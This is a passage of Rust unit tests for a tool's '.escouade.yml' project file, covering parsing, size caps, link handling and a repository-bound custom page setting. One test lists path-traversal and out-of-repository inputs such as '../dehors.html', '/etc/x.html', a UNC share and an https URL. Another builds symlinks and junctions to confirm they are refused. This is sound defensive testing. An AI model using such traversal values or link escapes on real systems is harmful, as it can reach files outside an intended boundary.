    let text = pf::write_team(None, Some(&key)).unwrap();
    assert!(text.contains("version: 1"));
    assert!(hint_of(&text).0.is_some());
}

#[test]
fn node_lines_count_crlf_and_lf_breaks() {
    let t = pf::tree("version: 1\r\nmarker: x\r\nworktrees:\n  per_agent: true\n").unwrap();
    let N::Map(e) = &t.v else { panic!() };
    let lines: Vec<u32> = e.iter().map(|(_, l, _)| *l).collect();
    assert_eq!(lines, [1, 2, 3]);
    let N::Map(w) = &e[2].2.v else { panic!() };
    assert_eq!((w[0].1, w[0].2.line), (4, 4));
    assert_eq!(t.line, 1);
}

/// ESC-653: `.escouade.yml` comes with the repository, so is a link there (a junction under
/// Windows, which needs no privilege) neither read nor written through, and nothing past 1 MiB.
#[test]
fn the_project_file_is_neither_read_nor_written_through_a_link_nor_past_its_cap() {
    let root = crate::paths::test_dir("pf-file-link");
    let outside = root.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    let project = root.join("project");
    std::fs::create_dir_all(&project).unwrap();
    let path = project.to_string_lossy().to_string();
    let file = project.join(pf::FILE);
    // A plain file is read and written.
    std::fs::write(&file, "version: 1\n").unwrap();
    assert_eq!(pf::file_text(&path).as_deref(), Some("version: 1\n"));
    assert_eq!(pf::file_to_write(&path).unwrap(), file);
    // Past the cap: neither read nor written again from nothing.
    std::fs::write(&file, vec![b'#'; (1 << 20) + 1]).unwrap();
    assert_eq!(pf::file_text(&path), None);
    assert!(pf::file_to_write(&path).is_err());
    std::fs::remove_file(&file).unwrap();
    // A link to a folder (a junction under Windows).
    assert!(crate::paths::make_dir_link(&outside, &file));
    assert_eq!(pf::file_text(&path), None);
    assert!(pf::file_to_write(&path).is_err());
    #[cfg(windows)]
    std::fs::remove_dir(&file).unwrap();
    #[cfg(unix)]
    std::fs::remove_file(&file).unwrap();
    // A link to a file elsewhere (under Windows only with the privilege of symbolic links).
    let secret = outside.join("secret.yml");
    std::fs::write(&secret, "version: 1\n").unwrap();
    if crate::paths::make_file_link(&secret, &file) {
        assert_eq!(pf::file_text(&path), None);
        assert!(pf::file_to_write(&path).is_err());
    } else {
        eprintln!("no symbolic link to a file allowed here: that part skipped");
    }
}

/// « Page à soi » the repository proposes (AP-7, ESC-677): a page of the repository, by its path relative
/// to it, that never leaves it; held with the commands until the user trusts the file; never set by the
/// window (`custom_page` is the machine's), and not written while empty.
#[test]
fn the_page_of_ones_own_is_a_key_held_until_trusted_that_never_leaves_the_repository() {
    let k = pf::key_of(pf::CUSTOM_PAGE).unwrap();
    assert_eq!(k.kind, pf::Kind::Page);
    assert!(k.command && !k.file_only);
    for good in ["revue.html", "design/revue.HTM", ".escouade/pages/lot.html"] {
        assert_eq!(pf::repo_page_problem(good), None, "{good}");
    }
    for bad in [
        "../dehors.html",
        "design/../../dehors.html",
        r"design\..\..\x.html",
        "/etc/x.html",
        r"\\serveur\x.html",
        "C:/x.html",
        "~/x.html",
        "https://exemple.org/x.html",
        "design/revue.js",
    ] {
        assert!(pf::repo_page_problem(bad).is_some(), "{bad}");
        let r = read(&format!("version: 1\npages:\n  custom: '{bad}'\n"));
        assert!(!r.values.contains_key(pf::CUSTOM_PAGE), "{bad}");
        assert_eq!(lines(&r.warnings), vec![Some(3)], "{bad}");
    }
    // Held with the commands: the project keeps none until trusted.
    let mut p = project();
    let r = read("pages:\n  custom: design/revue.html\n");
    pf::apply(&mut p, &r);
    assert!(p.file_custom_page.is_empty());
    let pending = p.shared.file.clone().unwrap().pending.unwrap();
    assert_eq!(
        pending.commands[pf::CUSTOM_PAGE],
        json!("design/revue.html")
    );
    p.shared.trusted = pending.hash;
    pf::apply(&mut p, &r);
    assert_eq!(p.file_custom_page, "design/revue.html");
    assert!(p.shared.file.clone().unwrap().pending.is_none());
    // The machine's page is no key of the file: the window setting it keeps nothing apart.
    let before = p.clone();
    p.custom_page = "C:/mes-pages/revue.html".into();
    assert!(pf::keep_local(&before, &mut p).is_empty());
    assert!(!pf::export_values(&p)
        .iter()
        .any(|(_, v)| v == &json!("C:/mes-pages/revue.html")));
    // Written as the file gave it; not at all while empty.
    assert!(pf::export_values(&p).contains(&(pf::CUSTOM_PAGE, json!("design/revue.html"))));
    assert!(!pf::export_values(&project())
        .iter()
        .any(|(k, _)| *k == pf::CUSTOM_PAGE));
    let schema = pf::schema();
    let key = &schema["properties"]["pages"]["properties"]["custom"];
    assert_eq!(key["type"], "string");
}

/// ESC-844: the ticket's spec rule and the decision it asked are gone. A file that still sets a `spec_rule` (alone or in
/// `board`) or a group of the docs' own settings is read all the same, those keys ignored without a warning; the
/// project's part of the Docs (`parts.docs`), retired by ESC-848, is read the same way: ignored without a warning.
#[test]
fn a_file_with_a_spec_rule_or_the_docs_settings_is_read_without_an_error() {
    for text in [
        "version: 1\nspec_rule: true\nworktrees:\n  dir: wt\n",
        "version: 1\nspecRule: \"Laisse une décision\"\nworktrees:\n  dir: wt\n",
        "version: 1\nboard:\n  spec_rule: true\nworktrees:\n  dir: wt\n",
        "version: 1\ndocs:\n  branch: docs\n  spec_rule: true\nworktrees:\n  dir: wt\n",
    ] {
        let r = read(text);
        assert_eq!(r.values["worktrees.dir"], json!("wt"), "{text}");
        assert_eq!(r.values.len(), 1, "{text}: {:?}", r.values);
        assert!(r.warnings.is_empty(), "{text}: {:?}", r.warnings);
    }
    let r = read("version: 1\nspec_rule: true\nparts:\n  docs: false\n  memory: false\n");
    assert!(!r.values.contains_key("parts.docs"), "{:?}", r.values);
    assert_eq!(r.values["parts.memory"], json!(false));
    assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    let out = pf::write(
        Some("version: 1\nspec_rule: true\nworktrees:\n  dir: wt\n"),
        &[("worktrees.per_agent", json!(true))],
    )
    .unwrap();
    assert!(
        !out.contains("spec_rule") && out.contains("dir: wt"),
        "{out}"
    );
}
